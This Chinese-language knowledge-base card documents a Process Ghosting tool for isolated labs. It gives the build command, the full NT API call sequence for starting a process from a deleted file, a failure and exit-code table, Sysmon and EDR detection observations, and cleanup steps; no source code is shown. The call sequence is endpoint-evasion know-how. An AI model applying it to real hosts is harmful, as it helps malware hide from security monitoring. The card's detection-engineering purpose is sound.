条件：仅在已授权隔离靶场或自有测试虚拟机使用；`<PAYLOAD_PE>` 为自备无害 AMD64 PE32+ 最小测试文件，无外部导入、TLS 与 CLR 目录，路径不在系统目录或 Program Files；临时文件在系统临时目录创建并在关闭句柄时删除；禁止对系统进程、PPL/受保护进程、第三方软件或生产主机运行，禁止提交编译产物、PE 样本与真实恶意载荷；`--selftest` 只做离线配置与 PE 校验。
检测/噪声：一次成功运行产生临时文件创建/删除（Sysmon 11/23/26）、由 `NtCreateProcessEx(Section)` 创建且磁盘无对应文件的进程、对子进程 `PEB` 与参数块的写入，以及 `NtCreateThreadEx` 初始线程；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessGhosting.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `ProcessGhosting.exe`，编译产物不提交）。

## 预期行为与失败分支

正常链路：`wmain` 解析命令行并按 `命令行 > CSKF_* > JSON > 编译宏` 合并配置与路径护栏（`config.loaded`）→ 读取并校验 `<PAYLOAD_PE>` 的 DOS/NT 签名、PE32+/AMD64、节表、`SizeOfImage` 与空导入/TLS/CLR 目录（`pe.checked`）→ `NtCreateFile` 在临时目录创建带 `DELETE` 权限的文件（`file.created`）→ `NtWriteFile` 写入 PE（`file.written`）→ `NtSetInformationFile(FileDispositionInformation)` 置删除挂起（`file.disposition`）→ `NtCreateSection(SEC_IMAGE)`（`section.created`）→ `NtClose` 关闭文件句柄完成删除（`file.deleted`）→ `NtCreateProcessEx(Section)`（`process.created`）→ 读子进程 PEB 计算入口（`peb.read`）→ 复制归一化 `RTL_USER_PROCESS_PARAMETERS` 与环境块并更新 `PEB.ProcessParameters`（`params.ready`）→ `NtCreateThreadEx`（`thread.created`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 守卫按序关闭线程、进程、节句柄，退出 0；自备测试进程返回非 0 时退 2（`E_INTERNAL`）。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界、`--disposition` 非法 | 合并阶段拒绝，不创建临时文件或进程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在、超 260 字符或含 `..`/UNC | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON `payload_pe`/`log_level` 类型不符 | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<PAYLOAD_PE>`，仅靠编译期默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| `<PAYLOAD_PE>` 位于系统目录、Windows 目录或 Program Files，或超 64 MiB | 护栏/读取阶段拒绝 | 1 或 3 | `E_ARG` / `E_VERIFY`（`fatal`） |
| DOS/NT 签名错误、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表越界 | PE 头校验拒绝，不创建临时文件 | 3 | `E_VERIFY`（`fatal`） |
| `<PAYLOAD_PE>` 导入/延迟导入/CLR/TLS 目录非空 | 拒绝并提示需无外部导入的最小测试 PE | 3 | `E_VERIFY`（`fatal`） |
| `NtCreateFile` 返回 `STATUS_ACCESS_DENIED` / `STATUS_SHARING_VIOLATION` | 不产生临时文件 | 4 | `E_PERM`（`file.created`） |
| `NtWriteFile` 失败或短写 | 删除临时文件并关闭句柄 | 3 或 4 | `E_VERIFY` / `E_PERM`（`file.written`） |
| `NtSetInformationFile` 返回 `STATUS_CANNOT_DELETE (0xC0000121)` 或 `STATUS_DELETE_PENDING (0xC0000056)` | 删除临时文件并关闭句柄，不建节 | 3 | `E_VERIFY`（`file.disposition`） |
| `NtCreateSection(SEC_IMAGE)` 返回 `STATUS_INVALID_IMAGE_FORMAT (0xC000007B)` 等 | 尝试以 `DeleteFile=FALSE` 撤销删除挂起，删除临时文件并关闭句柄 | 3 或 4 | `E_VERIFY` / `E_PERM`（`section.created`） |
| `NtCreateProcessEx` 返回 `STATUS_IMAGE_MACHINE_TYPE_MISMATCH (0xC0000454)` 或其他失败 | 关闭 `hSection`；无子进程产生 | 3 或按错误分类 | `E_VERIFY` / `E_INTERNAL`（`process.created`） |
| 子进程 PEB 读取失败或 `ImageBaseAddress` 为空 | `TerminateProcess` 自建子进程并等待回收，关闭 `hSection` | 2 或 4 | `E_INTERNAL` / `E_PERM`（`peb.read`） |
| `RtlCreateProcessParametersEx` 失败或参数/环境块无法在原地址分配 | 终止自建子进程；归一化参数不能换地址重试 | 2 | `E_INTERNAL`（`params.ready`） |
| `NtCreateThreadEx` 失败 | 终止自建子进程并等待回收，关闭 `hSection` | 2 或 4 | `E_INTERNAL` / `E_PERM`（`thread.created`） |
| `WaitForSingleObject` 超时或失败 | 记 WARN，`TerminateProcess` 自建子进程并等待回收 | 2 | `E_TIMEOUT` / `E_INTERNAL`（`terminate.ok`） |
| 子进程退出码非 0（常见于参数块缺失或 CRT 初始化异常） | 记录 `process.exited` 及非零判定，关闭句柄 | 2 | `E_INTERNAL` |
| `--disposition ex` 在不支持 `FileDispositionInformationEx` 的系统上调用 | 置位阶段失败，按 NTSTATUS 分类退出并清理临时文件 | 3 或 4 | `E_VERIFY` / `E_PERM`（`file.disposition`） |
| `--selftest` | 只校验配置、路径与 PE 头并输出样例日志行，不创建临时文件或进程 | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明、Elastic 对 Process Ghosting 的分析与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。

库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 的 Process Ghosting 行（`NtSetInformationFile`、`NtCreateSection`、`NtCreateProcessEx` 为核心调用，4688 缺失或父子关系错乱，Event ID 25/11 的适用边界）、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md) 第 3.3 节、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[上游 process_ghosting README](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/README.md)（载荷为未命名 `MEM_IMAGE`、`GetProcessImageFileName` 返回空串、无 RWX、仅新进程）、[上游 process_env.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/process_env.cpp)（归一化参数按原地址复制与 `PEB.ProcessParameters` 更新）、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)。

- **内核/EDR 进程创建遥测（核心判据）**：`PsSetCreateProcessNotifyRoutineEx` 的 `PS_CREATE_NOTIFY_INFO` 在首个线程创建时触发，此时临时文件已删除。回调中 `FileObject` 指向已删除文件，`FileOpenNameAvailable` 常为 0（具体取值与 `ImageFileName`、`CommandLine` 填充随版本与 EDR 实现变化，写卡时回填）；按 PID 调 `QueryFullProcessImageNameW` / `GetProcessImageFileName` 常得到空串或无法解析的路径。EDR 侧建议以「进程创建回调的 `FileObject` 无有效磁盘路径 / 文件已删」与「`NtCreateProcessEx(SectionHandle != NULL)`」关联判定，库内 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 将 `SectionHandle` 非空列为该项核心特征。Elastic Security 在进程创建事件中通过检查 `FILE_OBJECT` 异常报告 `process.Ext.defense_evasions`（字段枚举与版本写卡时回填）。
- **磁盘无可执行文件对应与文件侧事件**：临时目录在短时间内出现 `cskf-ghost-*.tmp` 写入并随即删除。Sysmon 事件 ID 11（FileCreate）可记录 `UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`TargetFilename`、`CreationUtcTime`，配置见 [11_file_create/include_executables.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/11_file_create/include_executables.xml)；事件 ID 23（FileDelete，记录 `TargetFilename`、`User`）与 26（FileDeleteDetected，记录 `TargetFilename`、`Hashes`）是否因删除挂起而触发，取决于 Sysmon 版本与包含/排除规则，写卡时回填；库内示例见 [23_file_delete/include_user_writable_folders.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/23_file_delete/include_user_writable_folders.xml) 与 [26_file_delete_detected/include_user_writable_folders.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/26_file_delete_detected/include_user_writable_folders.xml)。删除后按路径打开文件返回 `STATUS_FILE_DELETED (0xC0000123)`，删除挂起期间外部打开返回 `STATUS_DELETE_PENDING (0xC0000056)`；同时进程 `PEB.ProcessParameters.ImagePathName` / `CommandLine` 指向不存在的路径，是内存侧与磁盘侧交叉核对的切入点。
- **Sysmon 事件 ID 1（ProcessCreate）与安全日志 4688**：本卡工具进程会产生 Sysmon 1 与 4688，`CommandLine` 含 `--payload`、`--wait-ms`、`--disposition`；Ghost 子进程由 `NtCreateProcessEx` 创建，不走 `CreateProcessW`，4688 与 Sysmon 1 对它的记录情况（缺失、Image 为空或父子关系错乱）按 Windows 版本与 Sysmon 配置写卡时回填。库内 [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md) 与 [1_process_creation/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/1_process_creation/include_all.xml) 记录事件字段与全量采集配置。
- **Sysmon 事件 ID 8（CreateRemoteThread）、10（ProcessAccess）、25（ProcessTampering）与 7（ImageLoaded）**：本链用 `NtCreateThreadEx` 在自建进程中创建初始线程，Sysmon 8 是否覆盖该调用在不同版本上存在差异，写卡时回填；对子进程 PEB 与参数块的 `NtWriteVirtualMemory` 可能对应 Sysmon 10（`SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`），实际字段表现写卡时回填；本链不调用 `NtUnmapViewOfSection`、也不在进程创建后覆写映像，因此通常不产生 Sysmon 25（ProcessTampering，`RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`Type`），是否触发写卡时回填；载荷未由加载器正常加载，Sysmon 7 是否出现对应 `ImageLoaded` 写卡时回填。库内 [25_process_tampering/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/25_process_tampering/include_all.xml) 与 [8_create_remote_thread/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/8_create_remote_thread/include_all.xml)、[10_process_access/include_possible_dll_injection.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access/include_possible_dll_injection.xml) 供配置对照。
- **内存与 ETW-TI 侧遥测**：载荷在子进程中表现为未关联文件名的 `MEM_IMAGE` 节（非私有 RWX 页），并作为主模块连入 PEB；内存取证可对照 VAD 的 `MEM_IMAGE` 名称为空、`GetProcessImageFileName` 为空与进程命令行指向不存在文件这三项特征。具备内核回调或 `Microsoft-Windows-Threat-Intelligence` 专用消费者能力的 EDR 可观测 `NtSetInformationFile`、`NtCreateSection(SEC_IMAGE)`、`NtCreateProcessEx`、`NtWriteVirtualMemory`、`NtCreateThreadEx` 序列；普通 Sysmon/ETW 会话收不到 ETW-TI。SIGMA 规则与具体字段阈值：**写卡时回填**（未在本机实测）。
- **ATT&CK 回填**：父技术 `T1055`（Process Injection，战术 Stealth/TA0005、Privilege Escalation/TA0004，[官方页](https://attack.mitre.org/techniques/T1055/)）；同家族相关子技术 `T1055.012`（Process Hollowing，[官方页](https://attack.mitre.org/techniques/T1055/012/)）与 `T1055.013`（Process Doppelgänging，[官方页](https://attack.mitre.org/techniques/T1055/013/)，其检测策略 AN1501/DET0544 涉及 `NtCreateProcessEx` + `NtCreateThreadEx` 组合）。MITRE ATT&CK v20（2026-12-22 核对）的 T1055 子技术列表中未单列 Process Ghosting，专属子技术 ID：**写卡时回填**。

## 清理与回滚

- 程序内清理：置删除挂起后若 `NtCreateSection` 失败，先以 `DeleteFile = FALSE` 撤销挂起、`Close` 句柄并 `DeleteFileW` 删除临时文件；`NtCreateProcessEx` 之后若任一后续步骤失败或等待超时，调用 `TerminateProcess(hProcess, 1)` + `WaitForSingleObject(hProcess, 5000)` 结束自建子进程；`HandleGuard` 按逆序关闭 `hThread`、`hProcess`、`hSection`。编译产生的可执行文件不提交入库。
- 手工复核与结束残留进程：若工具被强行终止，临时文件可能处于删除挂起状态，子进程可能仍在运行。按 PID 只结束本卡创建的测试子进程，例如 `taskkill /PID 1234 /F` 或 PowerShell `Stop-Process -Id 1234 -Force`（示例数字换成实际 PID），不要按映像名批量结束系统进程；在系统临时目录按 `cskf-ghost-*.tmp` 检索并用 `Remove-Item` 仅删除匹配的本卡临时文件，删除前确认非他人文件。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离靶场中的自备 `<PAYLOAD_PE>`、编译产物 `ProcessGhosting.exe` 与 `.obj`、临时配置 `cskf.json`、重定向的 `stderr` 日志；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、日志与脚本。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_PAYLOAD_PE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_PAYLOAD_PE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集事件临时调整过 Sysmon 配置，用 `sysmon64 -c` 加备份配置文件路径重新加载或恢复快照，删除采集到的 evtx 副本与临时日志，复核 Sysmon 配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-21 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-21 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Process Ghosting 调用链、检测映射与家族对照。
- [上游 process_ghosting/README.md](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/README.md)、[main.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/main.cpp)、[ntdll_undoc.h](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/ntdll_undoc.h)、[process_env.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/process_env.cpp)：删除挂起建节、`NtCreateProcessEx` 与 `NtCreateThreadEx` 声明、归一化进程参数构造的原文对照。
- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：4688 与 Sysmon 1/8/10/11/23/25/26 分工与模块化配置。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)：T1055 家族静态对照。
- [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：Sysmon 事件编号与字段说明。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | 标题与发布者 | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- | --- |
| Elastic Blog | What you need to know about Process Ghosting, a new executable image tampering attack（Gabriel Landau，Elastic） | <https://www.elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack> | 2021-06-15 发布，2026-12-22 核对 | 删除挂起→写 PE→`SEC_IMAGE`→关句柄→`NtCreateProcessEx`→进程参数→`NtCreateThreadEx` 时序；`FILE_DELETE_ON_CLOSE` 与 `FileDispositionInformation` 差异、`STATUS_CANNOT_DELETE`/`STATUS_DELETE_PENDING`/`STATUS_FILE_DELETED`、`PS_CREATE_NOTIFY_INFO.FileObject` 检测思路 |
| Microsoft Learn | NtSetInformationFile function（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntsetinformationfile> | 文档页 2026-12-22 核对 | `FileDispositionInformation (13)`、`FileDispositionInformationEx (64)`、`DELETE` 权限要求、置位后句柄仅可 `NtClose` 的约束 |
| Microsoft Learn | FILE_DISPOSITION_INFORMATION_EX structure（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/ns-ntddk-_file_disposition_information_ex> | 文档页 2026-12-22 核对 | `Flags` 取值 `FILE_DISPOSITION_DELETE (0x1)`、`POSIX_SEMANTICS (0x2)`、`FORCE_IMAGE_SECTION_CHECK (0x4)`、`ON_CLOSE (0x8)`、`IGNORE_READONLY_ATTRIBUTE (0x10)` 与 `STATUS_CANNOT_DELETE` 条件 |
| Microsoft Learn | CreateFileW / NtCreateFile（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew> | 文档页 2026-12-22 核对 | `FILE_FLAG_DELETE_ON_CLOSE` 与 `FILE_SUPERSEDE` 语义、后续按路径打开失败 |
| Microsoft Learn | Sysmon events / Sysmon（Microsoft Sysinternals） | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（2026-12-15 页面版本） | 事件 1/7/8/10/11/23/25/26 语义与 Schema |
| MITRE ATT&CK | Process Injection, T1055；Process Hollowing, T1055.012；Process Doppelgänging, T1055.013（MITRE） | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/012/> ；<https://attack.mitre.org/techniques/T1055/013/> | v20（2026-12-22 核对） | T1055 子技术清单（无 Process Ghosting 专属编号）、战术 Stealth/TA0005 与 Privilege Escalation/TA0004、AN1501/DET0544 检测方向 |
| hasherezade（库内上游原文） | Process Ghosting README 与源码（hasherezade） | <https://github.com/hasherezade/process_ghosting> | 库内原文目录 `上游原文/process_ghosting`，2026-12-22 核对 | 32 位仅支持 32 位系统、`MEM_IMAGE` 未命名、`GetProcessImageFileName` 返回空串、归一化参数原地址复制 |

未在官方文档中取得稳定结论或未在本机实测的事项：`FileDispositionInformationEx` 在不同 Windows 10/11 build 上的可用起始版本与扩展标志行为、`FILE_DISPOSITION_POSIX_SEMANTICS` 对删除挂起可见性的具体影响、非 NTFS 卷上的删除挂起结果、不同 build 下 `PS_CREATE_NOTIFY_INFO` 的 `ImageFileName`/`CommandLine`/`FileObject` 填充、Sysmon 1/7/8/10/23/25/26 在本调用链上的实际触发与字段枚举、ETW-TI 与 EDR 规则命中阈值、进程参数归一化布局在不同版本 `ntdll` 上的差异、VBS/HVCI 或 ASR 策略下的拦截表现，均留待隔离靶场回填；本卡证据状态为「文档核对」，不写成靶场实测。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号与 URL、Elastic 文章标题与地址归各自发布方所有，仅作出处标注与事实核对；第三方文档与上游源码的完整内容与使用条款以对应 URL 与库内原文目录中的许可文件为准。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、PID、基址与日志时间戳均为虚构。

取得日期：2026-12-22。
